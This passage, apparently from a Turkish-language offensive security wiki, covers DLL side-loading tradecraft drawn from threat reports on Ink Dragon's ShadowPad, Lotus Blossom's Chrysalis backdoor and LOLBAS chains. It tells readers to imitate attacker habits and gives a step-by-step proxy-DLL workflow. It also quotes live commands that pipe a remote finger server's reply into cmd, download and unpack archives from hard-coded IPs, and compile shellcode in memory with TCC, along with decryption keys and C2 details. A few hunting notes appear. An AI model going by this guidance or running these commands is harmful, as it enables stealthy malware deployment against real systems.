Check Point, Ink Dragon'ın temel yükü diskte şifreli tutarken meşru yazılımlara karışmak için ShadowPad'i **üç dosyalı bir üçlü** kullanarak nasıl dağıttığını açıkladı:<sup>[[12]](#references)</sup>

1. **İmzalı ana makine EXE'si** – AMD, Realtek veya NVIDIA gibi tedarikçilerin dosyaları kötüye kullanılır (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Saldırganlar çalıştırılabilir dosyayı bir Windows ikilisi gibi görünecek şekilde yeniden adlandırır (örneğin `conhost.exe`), ancak Authenticode imzası geçerliliğini korur.
2. **Kötü amaçlı yükleyici DLL'si** – EXE'nin yanına, beklenen adla bırakılır (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). DLL genellikle ScatterBrain çerçevesiyle gizlenmiş bir MFC ikilisidir; tek görevi şifrelenmiş blob'u bulmak, şifresini çözmek ve ShadowPad'i yansıtmalı olarak belleğe eşlemektir.
3. **Şifrelenmiş yük blob'u** – genellikle aynı dizinde `<name>.tmp` olarak saklanır. Yükün şifresi çözülüp bellek eşlemesi yapıldıktan sonra yükleyici, adli inceleme kanıtlarını yok etmek için TMP dosyasını siler.

Saldırı tekniği notları:

* İmzalı EXE'yi yeniden adlandırmak (PE üstbilgisindeki özgün `OriginalFileName` değerini korurken), dosyanın Windows ikilisi gibi görünmesini ve tedarikçi imzasını korumasını sağlar. Bu nedenle Ink Dragon'ın, aslında AMD/NVIDIA yardımcı programları olan `conhost.exe` görünümlü ikililer bırakma alışkanlığını taklit edin.
* Çalıştırılabilir dosya güvenilir kaldığından, çoğu izin listesi denetimi için yalnızca kötü amaçlı DLL'nizin onun yanına yerleştirilmesi yeterlidir. Yükleyici DLL'sini özelleştirmeye odaklanın; imzalı üst süreç genellikle değiştirilmeden çalıştırılabilir.
* ShadowPad'in şifre çözücüsü, TMP blob'un yükleyicinin yanında bulunmasını ve eşleme sonrasında dosyayı sıfırlayabilmek için yazılabilir olmasını bekler. Yük yüklenene kadar dizini yazılabilir tutun; belleğe alındıktan sonra OPSEC amacıyla TMP dosyası güvenle silinebilir.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Değiştirilmiş bir yan yükleme ana bilgisayarına gömülü yük

Ayrı bir şifrelenmiş blob içeren yan yükleme düzeninden farklı olarak bu varyant, XOR ile şifrelenmiş kabuk kodunu **değiştirilmiş bir ana bilgisayar yürütülebilir dosyasının içine** yerleştirir. Yürütülebilir dosya bitişiğindeki yükleyici DLL’yi yan yüklediğinde, DLL gömülü aşamayı okur, şifresini çözer ve bellekte çalıştırır. Her iki dosya da gereklidir: değiştirilmiş yürütülebilir dosyayı değiştirilmemiş bir kopyayla değiştirmek, gömülü aşamayı ortadan kaldırır. Ana bilgisayarın özgün imzasını veya karmasını koruduğunu varsaymayın.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS hazırlayıcısı + aşamalı arşiv yan yükleme zinciri (finger → tar/curl → WMI)

Operatörler, diskteki tek özel yapım öğenin güvenilir EXE'nin yanındaki kötü amaçlı DLL olması için DLL yan yüklemeyi LOLBAS ile birleştirir:<sup>[[1]](#references)</sup>

- **Uzaktan komut yükleyicisi (Finger):** Gizli PowerShell, `cmd.exe /c` başlatır, komutları bir Finger sunucusundan alır ve `cmd`'ye aktarır:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host`, TCP/79 üzerinden metin alır; `| cmd` sunucu yanıtını çalıştırarak operatörlerin ikinci aşama sunucusunu sunucu tarafında değiştirmesine olanak tanır.

- **Yerleşik indirme/çıkarma:** Zararsız uzantılı bir arşiv indirin, arşivi açın ve yan yükleme hedefini DLL ile birlikte rastgele bir `%LocalAppData%` klasörüne yerleştirin:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` ilerleme bilgisini gizler ve yönlendirmeleri izler; `tar -xf`, Windows'un yerleşik tar aracını kullanır.

- **WMI/CIM ile başlatma:** EXE'yi WMI üzerinden başlatın; böylece eş konumdaki DLL yüklenirken telemetride CIM tarafından oluşturulmuş bir süreç görünür:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Yerel DLL'leri tercih eden ikililerle çalışır (ör. `intelbq.exe`, `nearby_share.exe`); yük (ör. Remcos), güvenilir ad altında çalışır.

- **Avlama:** `/p`, `/m` ve `/c` birlikte göründüğünde `forfiles` için uyarı oluşturun; bu kullanım yönetici betiklerinin dışında yaygın değildir.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Vaka İncelemesi: NSIS bırakıcı + Bitdefender Submission Wizard yan yüklemesi (Chrysalis)

Yakın tarihli bir Lotus Blossom saldırısı, NSIS ile paketlenmiş bir bırakıcı dağıtmak için güvenilir bir güncelleme zincirini kötüye kullandı; bırakıcı, DLL yan yüklemeyi ve tamamen bellekte çalışan yükleri hazırladı.<sup>[[13]](#references)</sup>

Saldırı akışı
- `update.exe` (NSIS), `%AppData%\Bluetooth` klasörünü oluşturur, klasörü **GİZLİ** olarak işaretler, yeniden adlandırılmış bir Bitdefender Submission Wizard olan `BluetoothService.exe`'yi, kötü amaçlı bir `log.dll`'yi ve şifrelenmiş bir blob olan `BluetoothService`'i bırakır, ardından EXE'yi başlatır.
- Ana EXE, `log.dll` dosyasını içe aktarır ve `LogInit`/`LogWrite` işlevlerini çağırır. `LogInit` blob'u mmap ile yükler; `LogWrite` özel bir LCG tabanlı akışla (sabitler **0x19660D** / **0x3C6EF35F**, anahtar malzemesi önceki bir karmadan türetilir) şifresini çözer, arabelleğin üzerine düz metin kabuk kodunu yazar, geçici verileri serbest bırakır ve bu koda atlar.
- IAT kullanmamak için yükleyici, dışa aktarılan adları **FNV-1a taban değeri 0x811C9DC5 + asal sayı 0x1000193** ile karmalayarak API'leri çözümler; ardından Murmur tarzı bir çığ etkisi (**0x85EBCA6B**) uygular ve tuz eklenmiş hedef karmalarla karşılaştırır.

Ana kabuk kodu (Chrysalis)
- PE benzeri bir ana modülün şifresini, `gQ2JR&9;` anahtarıyla beş geçiş boyunca toplama/XOR/çıkarma işlemlerini yineleyerek çözer; ardından içe aktarımları çözümlemeyi tamamlamak için `Kernel32.dll` → `GetProcAddress` işlevini dinamik olarak yükler.
- DLL ad dizelerini çalışma zamanında karakter başına bit döndürme/XOR dönüşümleriyle yeniden oluşturur, ardından `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32` dosyalarını yükler.
- **PEB → InMemoryOrderModuleList** üzerinde dolaşan, her dışa aktarma tablosunu 4 baytlık bloklar halinde Murmur tarzı karıştırmayla ayrıştıran ikinci bir çözümleyici kullanır; yalnızca karma bulunamazsa `GetProcAddress` işlevine başvurur.

Gömülü yapılandırma ve C2
- Yapılandırma, bırakılan `BluetoothService` dosyasının içindeki **0x30808 uzaklığında** (boyut **0x980**) bulunur ve `qwhvb^435h&*7` anahtarıyla RC4 kullanılarak şifresi çözülür; böylece C2 URL'si ve User-Agent ortaya çıkar.
- İşaretçi paketler, noktayla ayrılmış bir ana makine profili oluşturup `4Q` etiketini başa ekler; ardından HTTPS üzerinden `HttpSendRequestA` çağrısından önce `vAuig34%^325hGV` anahtarıyla RC4 kullanarak şifreler. Yanıtların şifresi RC4 ile çözülür ve bir etiket seçiciyle yönlendirilir (`4T` kabuk, `4V` süreç yürütme, `4W/4X` dosya yazma, `4Y` okuma/veri sızdırma, `4\\` kaldırma, `4` sürücü/dosya numaralandırma + parçalı aktarım durumları).
- Yürütme modu komut satırı bağımsız değişkenlerine göre belirlenir: bağımsız değişken yoksa `-i` parametresini gösteren kalıcılık (hizmet/Run anahtarı) yüklenir; `-i` kendini `-k` ile yeniden başlatır; `-k` yüklemeyi atlayıp yükü çalıştırır.

Gözlemlenen alternatif yükleyici
- Aynı izinsiz girişte Tiny C Compiler bırakıldı ve `C:\ProgramData\USOShared\` konumundan `svchost.exe -nostdlib -run conf.c` çalıştırıldı; `libtcc.dll` de yanında bulunuyordu. Saldırganın sağladığı C kaynak kodu kabuk kodunu gömüyor, derliyor ve bir PE dosyasını diske yazmadan bellekte çalıştırıyordu. Şöyle çoğaltılabilir:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- TCC tabanlı bu derleme ve çalıştırma aşaması, `Wininet.dll` dosyasını çalışma zamanında içe aktardı ve sabit kodlanmış bir URL'den ikinci aşama kabuk kodunu aldı; böylece derleyici çalıştırması gibi görünen esnek bir yükleyici sağladı.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>İmzalı ana makineye yan yükleme: dışa aktarma vekilliği ve ana makine iş parçacığını bekletme

Bazı DLL yan yükleme zincirleri, kötü amaçlı DLL yüklendikten sonra çökmesini önlemek yerine meşru ana makinenin sonraki aşamaları sorunsuz yükleyecek kadar uzun süre çalışmasını sağlayan **kararlılık iyileştirmeleri** ekler.<sup>[[11]](#references)</sup>

Gözlemlenen düzen
- Güvenilir bir EXE'yi, `version.dll` gibi beklenen bağımlılık adını kullanan kötü amaçlı bir DLL'nin yanına bırakın.
- Kötü amaçlı DLL, içe aktarımların çözümlemesinin başarılı olmayı sürdürmesi ve ana makine sürecinin çalışmaya devam etmesi için **beklenen tüm dışa aktarımları** gerçek sistem DLL'sine (örneğin `%SystemRoot%\\System32\\version.dll`) vekil olarak yönlendirir.
- Yüklendikten sonra kötü amaçlı DLL, ana iş parçacığının çıkmak veya süreci sonlandıracak kod yollarını çalıştırmak yerine sonsuz bir `Sleep` döngüsüne girmesi için **ana makinenin giriş noktasını yamalar** .
- Yeni bir iş parçacığı asıl kötü amaçlı işi yapar: sonraki aşama DLL'sinin adının veya yolunun şifresini çözer (RC4/XOR yaygındır), ardından `LoadLibrary` ile DLL'yi başlatır.

Bu neden önemli
- Normal DLL vekilliği API uyumluluğunu korur, ancak ana makinenin sonraki aşamalar için yeterince uzun süre çalışır durumda kalacağını garanti etmez.
- Ana iş parçacığını `Sleep(INFINITE)` içinde bekletmek, yükleyici bir çalışan iş parçacığında şifre çözme, hazırlık veya ağ önyüklemesi gerçekleştirirken imzalı sürecin bellekte kalmasını sağlamanın basit bir yoludur.
- Yalnızca şüpheli bir `DllMain` aramak, ilgi çekici davranış ana bilgisayarın giriş noktası yamalandıktan ve ikincil bir iş parçacığı başlatıldıktan sonra gerçekleşiyorsa bu örüntüyü gözden kaçırır.

Asgari iş akışı
1. İmzalı ana bilgisayar EXE dosyasını kopyalayın ve yerel dizinden hangi DLL'yi yüklediğini belirleyin.
2. Aynı işlevleri dışa aktaran ve bunları meşru DLL'ye yönlendiren bir vekil DLL oluşturun.
3. `DllMain(DLL_PROCESS_ATTACH)` içinde bir çalışan iş parçacığı oluşturun.
4. Bu iş parçacığından, `Sleep` üzerinde döngüye girmesi için ana bilgisayarın giriş noktasına veya ana iş parçacığı başlatma yordamına yama uygulayın.
5. Sonraki aşama DLL'sinin adını/yapılandırmasını çözün ve `LoadLibrary` çağrısı yapın ya da yükü elle belleğe eşleyin.

Savunma açısından incelenecek noktalar
- İmzalı süreçlerin `version.dll` veya benzer şekilde yaygın kitaplıkları `System32` yerine kendi uygulama dizinlerinden yüklemesi.
- Görüntü yüklendikten kısa süre sonra süreç giriş noktasında bellek yamaları uygulanması; özellikle `Sleep`/`SleepEx` işlevlerine yönlendirilen atlama/çağrı komutları.
- Bir vekil DLL tarafından oluşturulan ve şifresi çözülmüş bir ada sahip ikinci bir DLL'de hemen `LoadLibrary` çağrısı yapan iş parçacıkları.
- `ProgramData`, `%TEMP%` veya arşivlerin açıldığı yollar gibi yazılabilir hazırlık dizinlerinde, üreticiye ait yürütülebilir dosyaların yanına yerleştirilen tüm dışa aktarımları içeren vekil DLL'ler.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Red Canary – İstihbarat İçgörüleri: Ocak 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - TPQMAssistant.exe Kullanılarak Ayrıcalık Yükseltme](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Asistanı UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL Ele Geçirme](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows'ta DLL ele geçirme. Basit bir C örneği.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore, Avrupa'yı Hedefleyen Yeni Zararlı Yazılımlar Dağıtıyor](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: DLL Ele Geçirme Saldırıları Windows Yardımcı Araçlarıyla Buluşunca](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals İşlem İzleyicisi](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Dijital İkizler: Gh0st RAT Dağıtan ve Gelişen Kimliğe Bürünme Kampanyalarının Anatomisi](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Kesişen Çıkarlar: Güneydoğu Asya'daki Bir Hükümeti Hedef Alan Tehdit Kümelerinin Analizi](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Ink Dragon'ın İçine Yolculuk: Gizli Bir Saldırı Operasyonunun Aktarma Ağını ve İç İşleyişini Ortaya Çıkarma](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalis Arka Kapısı: Lotus Blossom araç takımına derinlemesine bir bakış](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL ele geçirme zinciri](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – İranlı APT Screening Serpens'in 2026 Casusluk Kampanyalarını İzleme](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Hızlı ve Öfkeli: İran Çatışması Sırasında Nimbus Manticore Operasyonları](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Görev Eylemleri](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062, Güneydoğu Asya Hükümetlerini ve Kritik Altyapıyı Hedef Alıyor](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Elastic Defend 9.5.0 ile Windows DLL Arama Sırası Ele Geçirme Saldırısını Yeniden Oluşturma ve Tespit Etme](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Native AOT ile yerel kitaplıklar oluşturma](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native AOT ile yerel dışa aktarımlar](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Dinamik bağlantı kitaplığı arama sırası](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE biçimi](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Meşru Yazılımlara Gömülü Bir SectopRAT Varyantının Ortaya Çıkarılması](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – LIGHTSHOW'u Çalmak (Birinci Bölüm)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – FlashHole Operasyonu](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – XAML tabanlı .NET yükleme çerçevesi NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Araştırması – SlippyNunchucks, Sogou Giriş Yöntemi’nin marka tanıtım mekanizmasını ele geçiriyor](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Birim 42 – QUIC ve Covert: Güneydoğu Asya Hükûmetlerini Hedef Alan Yeni HTTP/3 Destekli RAT'ler](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
